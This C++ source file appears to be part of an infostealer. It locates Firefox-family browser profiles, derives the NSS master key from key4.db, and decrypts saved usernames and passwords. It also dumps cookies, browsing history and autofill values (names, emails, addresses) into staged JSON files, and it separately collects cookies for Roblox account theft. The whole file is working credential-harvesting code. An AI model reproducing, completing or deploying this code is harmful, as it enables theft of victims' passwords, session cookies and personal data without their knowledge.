#include "collector.hpp"

// ---------- Firefox / NSS ----------

struct DerItem { unsigned char tag; Bytes value; };

bool der_tlv(const Bytes& data, size_t off, DerItem& item, size_t& next) {
    if (off + 2 > data.size()) return false;
    unsigned char tag = data[off++];
    size_t length = data[off++];
    if (length & 0x80) {
        size_t n = length & 0x7F;
        if (!n || off + n > data.size()) return false;
        length = 0;
        for (size_t i = 0; i < n; ++i) length = (length << 8) | data[off++];
    }
    if (off + length > data.size()) return false;
    item.tag = tag;
    item.value.assign(data.begin() + off, data.begin() + off + length);
    next = off + length;
    return true;
}

std::vector<DerItem> der_items(const Bytes& data) {
    std::vector<DerItem> out;
    size_t off = 0;
    while (off < data.size()) {
        DerItem item{};
        size_t next = 0;
        if (!der_tlv(data, off, item, next)) break;
        out.push_back(item);
        off = next;
    }
    return out;
}

std::string oid_str(const Bytes& raw) {
    if (raw.empty()) return "";
    std::vector<unsigned long long> vals = {(unsigned long long)(raw[0] / 40), (unsigned long long)(raw[0] % 40)};
    unsigned long long n = 0;
    for (size_t i = 1; i < raw.size(); ++i) {
        n = (n << 7) | (raw[i] & 0x7F);
        if (!(raw[i] & 0x80)) { vals.push_back(n); n = 0; }
    }
    std::string out;
    for (auto v : vals) out += std::to_string(v) + ".";
    if (!out.empty()) out.pop_back();
    return out;
}

std::string find_oid(const std::vector<DerItem>& items) {
    for (const auto& item : items) if (item.tag == 0x06) return oid_str(item.value);
    return "";
}

Bytes pkcs7_strip(const Bytes& data, size_t block) {
    if (data.empty() || !block || data.size() % block) return data;
    size_t pad = data.back();
    if (pad >= 1 && pad <= block && data.size() >= pad) {
        bool valid = true;
        for (size_t i = 0; i < pad; ++i) if (data[data.size() - 1 - i] != pad) { valid = false; break; }
        if (valid) return Bytes(data.begin(), data.end() - pad);
    }
    return data;
}

Bytes cbc_decrypt(const Bytes& data, const Bytes& key, const Bytes& iv, bool unpad) {
    Bytes k = key;
    if (k.size() == 24) {
        Bytes out = des3_cbc_decrypt(k, iv, data);
        return unpad ? pkcs7_strip(out, 8) : out;
    }
    if (k.size() == 16 || k.size() == 32) {
        Bytes out = aes_cbc_decrypt(k, iv, data);
        return unpad ? pkcs7_strip(out, 16) : out;
    }
    return {};
}

Bytes pbe_decrypt(const Bytes& item, const Bytes& password, const Bytes& global_salt) {
    DerItem top{};
    size_t next = 0;
    if (!der_tlv(item, 0, top, next)) return {};
    auto parts = der_items(top.value);
    if (parts.size() < 2) return {};
    auto alg = der_items(parts[0].value);
    std::string oid = find_oid(alg);
    const Bytes& ciphertext = parts[1].value;
    if (oid == "1.2.840.113549.1.12.5.1.3") {
        std::vector<DerItem> params;
        if (alg.size() > 1) params = der_items(alg[1].value);
        Bytes entry_salt;
        for (const auto& p : params) if (p.tag == 0x04) { entry_salt = p.value; break; }
        if (entry_salt.empty()) return {};
        Bytes hp = sha1(concat(global_salt, password));
        Bytes pes = entry_salt;
        if (pes.size() < 20) pes.insert(pes.end(), 20 - pes.size(), 0);
        Bytes chp = sha1(concat(hp, entry_salt));
        Bytes k1 = hmac_sha1(chp, concat(pes, entry_salt));
        Bytes tk = hmac_sha1(chp, pes);
        Bytes k2 = hmac_sha1(chp, concat(tk, entry_salt));
        Bytes k = concat(k1, k2);
        if (k.size() < 32) return {};
        return cbc_decrypt(ciphertext, Bytes(k.begin(), k.begin() + 24), Bytes(k.end() - 8, k.end()), false);
    }
    if (oid == "1.2.840.113549.1.5.13") {
        if (alg.size() < 2) return {};
        auto scheme = der_items(alg[1].value);
        if (scheme.size() < 2) return {};
        auto kp = der_items(scheme[0].value);
        if (kp.size() < 2) return {};
        auto params = der_items(kp[1].value);
        Bytes salt;
        uint32_t iterations = 10000, key_len = 32;
        int int_index = 0;
        for (const auto& p : params) {
            if (p.tag == 0x04 && salt.empty()) salt = p.value;
            if (p.tag == 0x02) {
                uint32_t v = 0;
                for (unsigned char c : p.value) v = (v << 8) | c;
                if (int_index++ == 0) iterations = v;
                else key_len = v;
            }
        }
        Bytes prf_blob;
        for (const auto& p : params) if (p.tag == 0x30) { prf_blob = p.value; break; }
        std::string prf = find_oid(der_items(prf_blob));
        const wchar_t* prf_alg = prf == "1.2.840.113549.2.7" ? BCRYPT_SHA1_ALGORITHM : BCRYPT_SHA256_ALGORITHM;
        Bytes seed = global_salt;
        seed.insert(seed.end(), password.begin(), password.end());
        Bytes base;
        if (global_salt.size() == 48) { base.resize(48); bcrypt_hash(BCRYPT_SHA384_ALGORITHM, seed, {}, base); }
        else base = sha1(seed);
        if (base.size() > 48) base.resize(48);
        Bytes derived = pbkdf2(base, salt, iterations, key_len, prf_alg);
        auto ep = der_items(scheme[1].value);
        Bytes iv;
        for (const auto& p : ep) if (p.tag == 0x04) { iv = p.value; break; }
        Bytes full_iv = {0x04, 0x0E};
        full_iv.insert(full_iv.end(), iv.begin(), iv.end());
        return cbc_decrypt(ciphertext, derived, full_iv, false);
    }
    return {};
}

std::vector<Bytes> firefox_keys(const fs::path& key4) {
    std::vector<Bytes> keys;
    try {
        std::vector<std::vector<std::string>> rows;
        if (!db_query(key4, "SELECT item1,item2 FROM metaData WHERE id='password'", rows) || rows.empty() || rows[0].size() < 2) {
            failmsg("firefox: metadata password row missing");
            return {};
        }
        Bytes salt(rows[0][0].begin(), rows[0][0].end());
        Bytes check(rows[0][1].begin(), rows[0][1].end());
        Bytes plain = pbe_decrypt(check, {}, salt);
        Bytes stripped = pkcs7_strip(plain, 16);
        const char* marker = "password-check";
        bool bare = stripped.size() == 14 && std::memcmp(stripped.data(), marker, 14) == 0;
        bool prefixed = plain.size() >= 14 && std::memcmp(plain.data(), marker, 14) == 0;
        if (!bare && !prefixed) {
            failmsg("firefox: password check failed");
            return {};
        }
        rows.clear();
        if (!db_query(key4, "SELECT a11,a102,a0 FROM nssPrivate", rows))
            db_query(key4, "SELECT a11,a102 FROM nssPrivate", rows);
        Bytes kid = from_hex("f8000000000000000000000000000001");
        for (const auto& r : rows) {
            if (r.size() < 2) continue;
            Bytes a11(r[0].begin(), r[0].end());
            Bytes a102(r[1].begin(), r[1].end());
            if (a102 != kid || a11.empty()) continue;
            if (r.size() >= 3) {
                Bytes klass(r[2].begin(), r[2].end());
                if (!klass.empty() && klass != Bytes{0, 0, 0, 4}) continue;
            }
            Bytes key = pbe_decrypt(a11, {}, salt);
            if (key.size() % 16 == 0) key = pkcs7_strip(key, 16);
            if (key.size() == 48) key.resize(32);
            if ((key.size() == 24 || key.size() == 32) && std::find(keys.begin(), keys.end(), key) == keys.end()) keys.push_back(key);
            logmsg("firefox: unwrapped key len " + std::to_string(key.size()));
        }
        if (keys.empty()) failmsg("firefox: nssPrivate key missing");
    } catch (const std::exception& e) { failmsg(std::string("firefox key: ") + e.what()); }
    return keys;
}

std::string decrypt_login(const std::string& blob64, const std::vector<Bytes>& keys) {
    try {
        Bytes der = b64decode(blob64);
        DerItem top{};
        size_t next = 0;
        if (!der_tlv(der, 0, top, next) || keys.empty()) return "-";
        auto parts = der_items(top.value);
        if (parts.size() < 3) return "-";
        auto alg = der_items(parts[1].value);
        std::string oid = find_oid(alg);
        Bytes iv;
        for (const auto& p : alg) if (p.tag == 0x04) { iv = p.value; break; }
        const Bytes& ciphertext = parts[2].value;
        std::vector<Bytes> candidates;
        size_t block = 0;
        if (oid == "1.2.840.113549.3.7") { block = 8; for (const auto& k : keys) if (k.size() >= 24) candidates.push_back(Bytes(k.begin(), k.begin() + 24)); }
        else if (oid == "2.16.840.1.101.3.4.1.42") { block = 16; for (const auto& k : keys) if (k.size() >= 32) candidates.push_back(Bytes(k.begin(), k.begin() + 32)); }
        else return "-";
        if (iv.size() < block) return "-";
        for (const auto& key : candidates) {
            std::string text = readable(cbc_decrypt(ciphertext, key, iv, true));
            if (text != "-" && text.rfind("hex:", 0) != 0 && text.rfind("base64:", 0) != 0) return text;
        }
    } catch (...) { return "-"; }
    return "-";
}

std::vector<fs::path> firefox_profiles(const std::string& browser, const fs::path& root) {
    std::vector<fs::path> found;
    fs::path ini = root.parent_path() / "profiles.ini";
    std::error_code ec;
    if (fs::exists(ini, ec)) {
        std::ifstream f(ini);
        std::string line;
        std::map<std::string, std::map<std::string, std::string>> sections;
        std::vector<std::string> order;
        std::string current;
        while (std::getline(f, line)) {
            if (!line.empty() && line.back() == '\r') line.pop_back();
            if (line.empty() || line[0] == '#' || line[0] == ';') continue;
            if (line.front() == '[' && line.back() == ']') {
                current = line.substr(1, line.size() - 2);
                if (std::find(order.begin(), order.end(), current) == order.end()) order.push_back(current);
                continue;
            }
            size_t eq = line.find('=');
            if (eq == std::string::npos || current.empty()) continue;
            sections[current][line.substr(0, eq)] = line.substr(eq + 1);
        }
        std::vector<std::string> defaults;
        for (const auto& section : order)
            if (section.rfind("Install", 0) == 0 && sections[section].count("Default")) {
                std::string ref = sections[section]["Default"];
                if (ref.rfind("Profile", 0) == 0 && std::find(defaults.begin(), defaults.end(), ref) == defaults.end()) defaults.push_back(ref);
            }
        std::vector<std::string> ordered = defaults;
        for (const auto& section : order) if (section.rfind("Profile", 0) == 0) ordered.push_back(section);
        for (const auto& section : ordered) {
            auto& vals = sections[section];
            std::string rel = vals["Path"];
            if (rel.empty()) continue;
            bool relative = vals["IsRelative"] != "0";
            fs::path candidate = relative ? root.parent_path() / rel : fs::path(rel);
            if (fs::is_directory(candidate, ec) && std::find(found.begin(), found.end(), candidate) == found.end()) found.push_back(candidate);
        }
        std::string names;
        for (const auto& p : found) names += p.filename().string() + ",";
        logmsg("firefox/" + browser + ": profiles.ini -> [" + names + "]");
    }
    if (fs::is_directory(root, ec)) {
        std::vector<fs::path> sorted;
        for (fs::directory_iterator it(root, ec), end; it != end && !ec; it.increment(ec))
            if (it->is_directory()) sorted.push_back(it->path());
        std::sort(sorted.begin(), sorted.end());
        for (const auto& p : sorted) if (std::find(found.begin(), found.end(), p) == found.end()) found.push_back(p);
    }
    return found;
}

// firefox PRTime = microseconds since 1970 (chromium uses a 1601 base)
static std::string format_unix_us(const std::string& value) {
    try {
        if (value.empty()) return "-";
        unsigned long long v = std::stoull(value);
        if (!v) return "-";
        std::time_t t = (std::time_t)(v / 1000000ULL);
        std::tm tm{};
        gmtime_s(&tm, &t);
        char buf[64]{};
        std::strftime(buf, sizeof(buf), "%Y-%m-%d %H:%M:%S", &tm);
        return buf;
    } catch (...) { return value.empty() ? "-" : value; }
}

void collect_firefox(const fs::path& stage) {
    for (const auto& [browser, relative] : FIREFOX_PROFILES_SPEC) {
        fs::path root = ROAM / relative;
        std::error_code ec;
        if (!fs::is_directory(root, ec)) { logmsg("firefox/" + browser + ": profiles root missing"); continue; }
        for (const auto& prof : firefox_profiles(browser, root)) {
            fs::path key4 = prof / "key4.db", logins = prof / "logins.json", cookies_db = prof / "cookies.sqlite";
            fs::path places = prof / "places.sqlite", forms = prof / "formhistory.sqlite";
            if (!fs::exists(logins, ec) && !fs::exists(cookies_db, ec) &&
                !fs::exists(places, ec) && !fs::exists(forms, ec)) continue;
            std::string label = browser + "_" + prof.filename().string();
            fs::path wdir = stage / "browser" / label;
            std::vector<Bytes> keys;
            if (fs::exists(key4, ec)) keys = firefox_keys(key4);
            std::vector<std::vector<std::string>> rows;
            if (!keys.empty() && fs::exists(logins, ec)) {
                J data = parse_json_file(logins);
                const J* list = data.get("logins");
                if (list && list->type == J::Arr) {
                    for (const auto& item : list->arr) {
                        rows.push_back({jstr(&item, "hostname"),
                                        decrypt_login(jstr(&item, "encryptedUsername"), keys),
                                        decrypt_login(jstr(&item, "encryptedPassword"), keys)});
                    }
                }
            }
            write_json_table(wdir / "logins.json", {"origin", "username", "password"}, rows);
            std::vector<std::vector<std::string>> cookies;
            if (fs::exists(cookies_db, ec)) {
                std::vector<std::vector<std::string>> db_rows;
                if (db_query(cookies_db, "SELECT host,name,path,value FROM moz_cookies", db_rows)) {
                    for (const auto& r : db_rows) if (r.size() >= 4) cookies.push_back({r[0], r[1], r[2], readable(Bytes(r[3].begin(), r[3].end()))});
                } else failmsg("firefox-cookies/" + label + ": query failed");
            }
            write_json_table(wdir / "cookies.json", {"host", "name", "path", "value"}, cookies);
            std::vector<std::vector<std::string>> roblox_rows;
            for (const auto& r : cookies)
                if (r.size() >= 4) roblox_rows.push_back({r[0], r[1], r[2], "-", r[3]});
            add_roblox_cookies(label, roblox_rows);
            // history: top sites by visits, timestamps on the firefox 1970 base
            std::vector<std::vector<std::string>> history;
            if (fs::exists(places, ec)) {
                std::vector<std::vector<std::string>> db_rows;
                if (db_query(places, "SELECT url,title,visit_count,last_visit_date FROM moz_places "
                                     "ORDER BY visit_count DESC LIMIT 2000", db_rows)) {
                    for (const auto& r : db_rows)
                        if (r.size() >= 4) history.push_back({r[0], r[1], r[2], format_unix_us(r[3])});
                } else failmsg("firefox-history/" + label + ": query failed");
            }
            write_json_table(wdir / "history.json", {"url", "title", "visits", "last_visit"}, history);
            // form autofill: saved field values (names, emails, addresses, searches)
            std::vector<std::vector<std::string>> autofill;
            if (fs::exists(forms, ec)) {
                std::vector<std::vector<std::string>> db_rows;
                if (db_query(forms, "SELECT fieldname,value,timesUsed FROM moz_formhistory "
                                    "ORDER BY timesUsed DESC LIMIT 1000", db_rows)) {
                    for (const auto& r : db_rows)
                        if (r.size() >= 3) autofill.push_back({r[0], r[1], r[2]});
                } else failmsg("firefox-autofill/" + label + ": query failed");
            }
            write_json_table(wdir / "autofill.json", {"field", "value", "used"}, autofill);
            Counts& c = counts_for(label);
            c.logins = (int)rows.size();
            c.cookies = (int)cookies.size();
            c.history = (int)history.size();
            c.autofill = (int)autofill.size();
        }
    }
}
